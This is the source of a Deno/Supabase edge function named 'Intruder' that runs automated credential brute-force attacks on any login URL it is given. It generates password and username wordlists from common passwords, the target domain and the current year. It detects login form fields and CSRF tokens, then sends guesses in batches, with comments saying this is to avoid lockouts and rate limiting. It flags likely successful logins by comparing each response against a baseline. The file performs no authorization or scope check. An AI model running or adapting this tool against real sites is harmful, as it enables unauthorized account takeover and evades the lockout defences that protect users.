import { serve } from "https://deno.land/std@0.168.0/http/server.ts";

const corsHeaders = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'authorization, x-client-info, apikey, content-type, x-supabase-client-platform, x-supabase-client-platform-version, x-supabase-client-runtime, x-supabase-client-runtime-version',
};

interface IntruderResult {
    payload: string;
    statusCode: number;
    contentLength: number;
    responseTime: number;
    redirectUrl?: string;
    match: boolean;
    matchReason: string;
    responseSnippet: string;
}

// ──────────────────────────────────────────
// AI WORDLIST GENERATION
// ──────────────────────────────────────────
function generateSmartWordlist(target: string, username: string, mode: 'passwords' | 'usernames'): string[] {
    if (mode === 'usernames') {
        return [
            'admin', 'administrator', 'root', 'user', 'test', 'guest', 'info', 'adm',
            'webmaster', 'manager', 'support', 'operator', 'superadmin', 'sysadmin',
            'admin1', 'admin123', 'adminadmin', 'demo', 'master', 'backup',
            'service', 'system', 'staff', 'moderator', 'editor', 'owner',
            // Target-based
            target.split('.')[0], `admin@${target}`, `info@${target}`, `root@${target}`,
        ].filter(Boolean);
    }

    // Password list — context-aware
    const domain = target.split('.')[0];
    const year = new Date().getFullYear();
    const years = [year, year - 1, year - 2];

    const base = [
        // Most common passwords (RockYou + SecLists top)
        'password', '123456', '12345678', '123456789', '1234567890',
        'admin', 'admin123', 'admin1234', 'password1', 'password123',
        'letmein', 'welcome', 'monkey', 'dragon', 'master',
        'qwerty', 'abc123', 'login', 'princess', 'passw0rd',
        '111111', '123123', 'shadow', 'sunshine', 'trust',
        'iloveyou', 'batman', 'access', 'hello', 'charlie',
        'donald', 'test', 'test123', 'root', 'toor',
        'P@ssw0rd', 'P@ssword1', 'Pa$$w0rd', 'Passw0rd!',
        'Welcome1', 'Welcome123', 'Admin123!', 'Admin@123',
        'changeme', 'changeme1', 'default', 'secret',
        'guest', 'guest123', 'temp', 'temp123',
        'pass', 'pass123', 'pass1234', 'passwd',
    ];

    // Year-based
    for (const y of years) {
        base.push(
            `${domain}${y}`, `${domain}@${y}`, `${domain}${y}!`,
            `admin${y}`, `password${y}`, `P@ssw0rd${y}`,
            `${y}`, `${y}!`, `${y}#`,
            `${domain}!${y}`,
        );
    }

    // Username-based derivations
    if (username) {
        base.push(
            username, `${username}123`, `${username}1234`, `${username}!`,
            `${username}@123`, `${username}${year}`, `${username}@${year}`,
        );
    }

    // Domain-specific
    base.push(
        domain, `${domain}123`, `${domain}1234`, `${domain}!`,
        `${domain}@123`, `${domain}#1`, `${domain}admin`,
    );

    return [...new Set(base)];
}

// ──────────────────────────────────────────
// FORM DETECTION
// ──────────────────────────────────────────
interface FormInfo {
    action: string;
    method: string;
    usernameField: string;
    passwordField: string;
    csrfField?: string;
    csrfValue?: string;
    extraFields: Record<string, string>;
}

function detectLoginForm(html: string, baseUrl: string): FormInfo | null {
    const lower = html.toLowerCase();

    // Find password field name
    const pwdMatch = html.match(/name=["']([^"']*(?:pass|pwd|password|senha|contraseña)[^"']*)["']/i);
    const passwordField = pwdMatch?.[1] || 'password';

    // Find username field
    const userPatterns = [
        /name=["']([^"']*(?:user|login|email|account|name|username|uname|usr)[^"']*)["']/i,
        /name=["'](j_username|log|user_login|identity|credential)["']/i,
    ];
    let usernameField = 'username';
    for (const pat of userPatterns) {
        const m = html.match(pat);
        if (m) { usernameField = m[1]; break; }
    }

    // Find form action
    const formMatch = html.match(/<form[^>]*action=["']([^"']*)["'][^>]*>/i);
    let action = formMatch?.[1] || '';
    if (action && !action.startsWith('http')) {
        action = action.startsWith('/') ? `${baseUrl}${action}` : `${baseUrl}/${action}`;
    }
    if (!action) action = baseUrl;

    // Find form method
    const methodMatch = html.match(/<form[^>]*method=["']([^"']*)["']/i);
    const method = methodMatch?.[1]?.toUpperCase() || 'POST';

    // CSRF token
    let csrfField: string | undefined;
    let csrfValue: string | undefined;
    const csrfPatterns = [
        /name=["'](csrf[_-]?token|_token|csrfmiddlewaretoken|authenticity_token|__RequestVerificationToken|_csrf|security_token)["'][^>]*value=["']([^"']*)["']/i,
        /value=["']([^"']*)["'][^>]*name=["'](csrf[_-]?token|_token|csrfmiddlewaretoken|authenticity_token)["']/i,
    ];
    for (const pat of csrfPatterns) {
        const m = html.match(pat);
        if (m) {
            if (m[1].length < m[2].length) {
                csrfField = m[1]; csrfValue = m[2];
            } else {
                csrfField = m[2]; csrfValue = m[1];
            }
            break;
        }
    }

    // Extra hidden fields
    const extraFields: Record<string, string> = {};
    const hiddenRegex = /<input[^>]*type=["']hidden["'][^>]*name=["']([^"']*)["'][^>]*value=["']([^"']*)["'][^>]*>/gi;
    let hm;
    while ((hm = hiddenRegex.exec(html)) !== null) {
        if (hm[1] !== csrfField && hm[1] !== passwordField && hm[1] !== usernameField) {
            extraFields[hm[1]] = hm[2];
        }
    }

    return { action, method, usernameField, passwordField, csrfField, csrfValue, extraFields };
}

// ──────────────────────────────────────────
// MATCH LOGIC — Content-Length / Status / Redirect / Body
// ──────────────────────────────────────────
interface BaselineResponse {
    status: number;
    contentLength: number;
    redirectUrl?: string;
    bodyHash: string;
}

function simpleHash(s: string): string {
    let hash = 0;
    for (let i = 0; i < Math.min(s.length, 2000); i++) {
        const chr = s.charCodeAt(i);
        hash = ((hash << 5) - hash) + chr;
        hash |= 0;
    }
    return hash.toString(36);
}

function checkMatch(
    res: { status: number; length: number; time: number; body: string; redirectUrl?: string },
    baseline: BaselineResponse,
    successIndicators: string[],
    failureIndicators: string[]
): { match: boolean; reason: string } {
    const lower = res.body.toLowerCase();

    // Check for explicit success indicators
    for (const indicator of successIndicators) {
        if (lower.includes(indicator.toLowerCase())) {
            return { match: true, reason: `Body contains success indicator: "${indicator}"` };
        }
    }

    // Check for explicit failure indicators — if present, NOT a match
    for (const indicator of failureIndicators) {
        if (lower.includes(indicator.toLowerCase())) {
            return { match: false, reason: `Body contains failure indicator: "${indicator}"` };
        }
    }

    // Status code divergence
    if (res.status !== baseline.status) {
        if (res.status === 302 || res.status === 301 || res.status === 303) {
            return { match: true, reason: `Redirect detected (${res.status}) — differs from baseline ${baseline.status}` };
        }
        if (res.status === 200 && baseline.status !== 200) {
            return { match: true, reason: `Status 200 — baseline was ${baseline.status}` };
        }
        return { match: true, reason: `Status changed: ${baseline.status} → ${res.status}` };
    }

    // Content-length divergence (>15% difference)
    if (baseline.contentLength > 0) {
        const diff = Math.abs(res.length - baseline.contentLength);
        const pct = (diff / baseline.contentLength) * 100;
        if (pct > 15) {
            return { match: true, reason: `Content-Length diverged: ${baseline.contentLength} → ${res.length} (${pct.toFixed(1)}% diff)` };
        }
    }

    // Redirect URL difference
    if (res.redirectUrl && res.redirectUrl !== baseline.redirectUrl) {
        return { match: true, reason: `Different redirect: ${res.redirectUrl}` };
    }

    // Body hash difference
    const hash = simpleHash(res.body);
    if (hash !== baseline.bodyHash) {
        return { match: true, reason: `Response body differs from baseline (hash: ${hash} vs ${baseline.bodyHash})` };
    }

    return { match: false, reason: 'Same as baseline (no divergence)' };
}

serve(async (req) => {
    if (req.method === 'OPTIONS') {
        return new Response(null, { headers: corsHeaders });
    }

    try {
        const body = await req.json();
        const {
            targetUrl,
            username,
            usernameField,
            passwordField,
            method = 'POST',
            payloads,
            payloadMode = 'passwords',
            csrfField,
            csrfValue,
            extraFields = {},
            autoDetect = true,
            successIndicators = ['dashboard', 'welcome', 'logout', 'my account', 'profile'],
            failureIndicators = ['invalid', 'incorrect', 'wrong', 'failed', 'error', 'denied', 'try again'],
        } = body;

        if (!targetUrl) {
            return new Response(
                JSON.stringify({ error: 'targetUrl is required' }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
            );
        }

        const domain = new URL(targetUrl).hostname;
        console.log(`[Intruder] Starting attack on ${targetUrl} | user: ${username} | mode: ${payloadMode}`);

        // Step 1: Fetch the login page for form detection + CSRF
        let formInfo: FormInfo | null = null;
        let loginPageCookies = '';

        if (autoDetect) {
            try {
                const pageResp = await fetch(targetUrl, {
                    headers: { 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36' },
                    redirect: 'follow',
                });
                const pageHtml = await pageResp.text();
                loginPageCookies = pageResp.headers.get('set-cookie') || '';
                formInfo = detectLoginForm(pageHtml, new URL(targetUrl).origin);
                console.log(`[Intruder] Detected form: action=${formInfo?.action} user=${formInfo?.usernameField} pass=${formInfo?.passwordField} csrf=${formInfo?.csrfField}`);
            } catch (e) {
                console.log(`[Intruder] Form detection failed: ${e}`);
            }
        }

        // Use detected or provided fields
        const actualUserField = usernameField || formInfo?.usernameField || 'username';
        const actualPassField = passwordField || formInfo?.passwordField || 'password';
        const actualMethod = method || formInfo?.method || 'POST';
        const actualAction = formInfo?.action || targetUrl;
        const actualCsrfField = csrfField || formInfo?.csrfField;
        const actualCsrfValue = csrfValue || formInfo?.csrfValue;
        const actualExtraFields = { ...formInfo?.extraFields, ...extraFields };

        // Step 2: Generate or use provided payloads
        const wordlist: string[] = payloads && payloads.length > 0
            ? payloads
            : generateSmartWordlist(domain, username || 'admin', payloadMode);

        console.log(`[Intruder] Wordlist: ${wordlist.length} payloads`);

        // Step 3: Establish baseline with a known-bad credential
        const baselinePayload = `baseline_invalid_${Date.now()}`;
        const baselineBody: Record<string, string> = {
            [actualUserField]: payloadMode === 'usernames' ? baselinePayload : (username || 'admin'),
            [actualPassField]: payloadMode === 'passwords' ? baselinePayload : 'invalidpassword_baseline',
            ...actualExtraFields,
        };
        if (actualCsrfField && actualCsrfValue) {
            baselineBody[actualCsrfField] = actualCsrfValue;
        }

        let baseline: BaselineResponse;
        try {
            const baseResp = await fetch(actualAction, {
                method: actualMethod,
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                    ...(loginPageCookies ? { 'Cookie': loginPageCookies } : {}),
                },
                body: new URLSearchParams(baselineBody).toString(),
                redirect: 'follow',
            });
            const baseText = await baseResp.text();
            baseline = {
                status: baseResp.status,
                contentLength: baseText.length,
                redirectUrl: baseResp.redirected ? baseResp.url : undefined,
                bodyHash: simpleHash(baseText),
            };
            console.log(`[Intruder] Baseline: status=${baseline.status} len=${baseline.contentLength} hash=${baseline.bodyHash}`);
        } catch (e) {
            console.error(`[Intruder] Baseline request failed: ${e}`);
            return new Response(
                JSON.stringify({ error: `Baseline request failed: ${e}` }),
                { status: 500, headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
            );
        }

        // Step 4: Attack in batches of 3 (to be respectful and avoid lockouts)
        const results: IntruderResult[] = [];
        const batchSize = 3;

        for (let i = 0; i < wordlist.length; i += batchSize) {
            const batch = wordlist.slice(i, i + batchSize);
            const batchPromises = batch.map(async (payload) => {
                try {
                    const attackBody: Record<string, string> = {
                        [actualUserField]: payloadMode === 'usernames' ? payload : (username || 'admin'),
                        [actualPassField]: payloadMode === 'passwords' ? payload : 'password',
                        ...actualExtraFields,
                    };
                    if (actualCsrfField && actualCsrfValue) {
                        attackBody[actualCsrfField] = actualCsrfValue;
                    }

                    const controller = new AbortController();
                    const timeoutId = setTimeout(() => controller.abort(), 10000);
                    const start = Date.now();

                    const resp = await fetch(actualAction, {
                        method: actualMethod,
                        headers: {
                            'Content-Type': 'application/x-www-form-urlencoded',
                            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                            ...(loginPageCookies ? { 'Cookie': loginPageCookies } : {}),
                        },
                        body: new URLSearchParams(attackBody).toString(),
                        redirect: 'follow',
                        signal: controller.signal,
                    });
                    clearTimeout(timeoutId);

                    const respBody = await resp.text();
                    const time = Date.now() - start;

                    const { match, reason } = checkMatch(
                        { status: resp.status, length: respBody.length, time, body: respBody, redirectUrl: resp.redirected ? resp.url : undefined },
                        baseline,
                        successIndicators,
                        failureIndicators
                    );

                    // Extract snippet
                    const snippet = respBody.substring(0, 200).replace(/\s+/g, ' ').trim();

                    return {
                        payload,
                        statusCode: resp.status,
                        contentLength: respBody.length,
                        responseTime: time,
                        redirectUrl: resp.redirected ? resp.url : undefined,
                        match,
                        matchReason: reason,
                        responseSnippet: snippet,
                    } as IntruderResult;
                } catch {
                    return {
                        payload,
                        statusCode: 0,
                        contentLength: 0,
                        responseTime: 0,
                        match: false,
                        matchReason: 'Request failed/timeout',
                        responseSnippet: '',
                    } as IntruderResult;
                }
            });

            const batchResults = await Promise.all(batchPromises);
            results.push(...batchResults);

            // Small delay between batches to avoid rate limiting
            if (i + batchSize < wordlist.length) {
                await new Promise(r => setTimeout(r, 200));
            }
        }

        const matches = results.filter(r => r.match);
        console.log(`[Intruder] Complete: ${results.length} tested, ${matches.length} matches`);

        return new Response(
            JSON.stringify({
                results,
                stats: {
                    totalTested: results.length,
                    matchCount: matches.length,
                    baseline: {
                        status: baseline.status,
                        contentLength: baseline.contentLength,
                        bodyHash: baseline.bodyHash,
                    },
                    formDetected: !!formInfo,
                    formInfo: formInfo ? {
                        action: formInfo.action,
                        method: formInfo.method,
                        usernameField: actualUserField,
                        passwordField: actualPassField,
                        hasCsrf: !!actualCsrfField,
                    } : null,
                    wordlistSize: wordlist.length,
                },
            }),
            { headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
        );

    } catch (error) {
        console.error('[Intruder] Error:', error);
        return new Response(
            JSON.stringify({ error: error instanceof Error ? error.message : 'Intruder attack failed' }),
            { status: 500, headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
        );
    }
});
